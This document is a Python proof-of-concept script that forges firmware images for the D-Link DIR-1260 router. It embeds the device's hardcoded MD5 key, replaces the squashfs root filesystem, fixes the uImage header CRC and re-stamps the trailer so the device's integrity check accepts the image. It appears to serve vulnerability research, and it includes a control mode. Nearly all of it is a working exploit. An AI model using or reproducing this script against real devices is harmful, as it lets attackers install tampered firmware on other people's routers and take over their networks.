#!/usr/bin/env python3
"""Forge a D-Link DIR-1260 (4.5.2, "deuteron" platform) firmware image that is accepted by the
device-side integrity check in libglobal.so:d_firmware_open ("firmware_check_signature").

The device computes (libglobal.so 0x2b594-0x2b658):
    key      = hex2bin("feb007bdabac4b40bff2b216aa23e597")        # hardcoded, rodata @0x947dc
    digest   = MD5(key || image[0 : len(image) - 0x14])           # md5_init/append/append/finish
    accepted = image[-0x14:-0x04] == digest and image[-0x04:] == 00 C0 FF EE
There is no public-key signature anywhere in the update chain, so anyone who owns the published
key can stamp an arbitrary image as "Signature OK!".

usage:
  forge_firmware.py verify  <original.bin>
  forge_firmware.py forge   <original.bin> <out.bin> --name <uImage name> [--squashfs <new.sqfs>]
  forge_firmware.py control <original.bin> <out.bin> --name <uImage name>
                            (same modification, but the ORIGINAL trailer is kept -> "Wrong signature!")
"""
import argparse
import hashlib
import struct
import sys
import zlib

KEY = bytes.fromhex("feb007bdabac4b40bff2b216aa23e597")   # libglobal.so @0x947dc
MAGIC = bytes.fromhex("00c0ffee")                         # big-endian u32 at image[-4:]
TRAILER_LEN = 0x14
UIMAGE_HDR = 64
SQFS_OFFSET = 0x340000


def split(image):
    if len(image) < 0x80 or image[-4:] != MAGIC:
        raise SystemExit("input has no 00C0FFEE trailer magic")
    body = image[:-TRAILER_LEN]
    digest = image[-TRAILER_LEN:-4]
    return body, digest


def stamp(body):
    """Append the keyed-MD5 'signature' the device expects."""
    return body + hashlib.md5(KEY + body).digest() + MAGIC


def uimage_fix_header(image):
    """Recompute the legacy uImage header CRC32 (hcrc over the 64-byte header with hcrc zeroed)."""
    hdr = bytearray(image[:UIMAGE_HDR])
    if hdr[:4] != b"\x27\x05\x19\x56":
        raise SystemExit("not a legacy uImage")
    hdr[4:8] = b"\0" * 4
    crc = zlib.crc32(bytes(hdr)) & 0xFFFFFFFF
    hdr[4:8] = struct.pack(">I", crc)
    return bytes(hdr) + image[UIMAGE_HDR:]


def modify(body, name, squashfs=None):
    body = bytearray(body)
    old = bytes(body[0x20:0x40])
    new = name.encode("ascii").ljust(32, b"\0")[:32]
    if len(new) > 32:
        raise SystemExit("name too long")
    body[0x20:0x40] = new
    if squashfs:
        raw = open(squashfs, "rb").read()
        if raw[:4] != b"hsqs":
            raise SystemExit("not a squashfs image")
        if body[SQFS_OFFSET:SQFS_OFFSET + 4] != b"hsqs":
            raise SystemExit("original image has no squashfs at 0x340000")
        tail = bytes(body[len(body) - 0x2C:])          # DTLT / DATAM block, kept as is
        body = bytearray(body[:SQFS_OFFSET]) + bytearray(raw) + bytearray(tail)
    return uimage_fix_header(bytes(body)), old.rstrip(b"\0").decode(), new.rstrip(b"\0").decode()


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("mode", choices=("verify", "forge", "control"))
    ap.add_argument("src")
    ap.add_argument("dst", nargs="?")
    ap.add_argument("--name", default="DIR_1260_PWNED_B15-10")
    ap.add_argument("--squashfs")
    a = ap.parse_args()
    image = open(a.src, "rb").read()
    body, digest = split(image)
    calc = hashlib.md5(KEY + body).digest()
    print("file            : %s (%d bytes)" % (a.src, len(image)))
    print("trailer digest  : %s" % digest.hex())
    print("MD5(key||image) : %s  -> %s" % (calc.hex(), "MATCH" if calc == digest else "MISMATCH"))
    if a.mode == "verify":
        return 0 if calc == digest else 1
    if not a.dst:
        raise SystemExit("dst missing")
    new, oldname, newname = modify(body, a.name, a.squashfs)
    print("uImage name     : %r -> %r" % (oldname, newname))
    if a.squashfs:
        print("squashfs        : replaced by %s (%d bytes)" % (a.squashfs, len(new) - SQFS_OFFSET - 0x2C))
    if a.mode == "forge":
        out = stamp(new)
        print("trailer         : re-stamped with hardcoded key")
    else:
        out = new + digest + MAGIC
        print("trailer         : ORIGINAL digest kept (control image)")
    open(a.dst, "wb").write(out)
    b2, d2 = split(out)
    print("output          : %s (%d bytes), MD5(key||body) = %s, stored = %s -> %s" % (
        a.dst, len(out), hashlib.md5(KEY + b2).hexdigest(), d2.hex(),
        "accepted by device check" if hashlib.md5(KEY + b2).digest() == d2 else "rejected by device check"))
    return 0


if __name__ == "__main__":
    sys.exit(main())
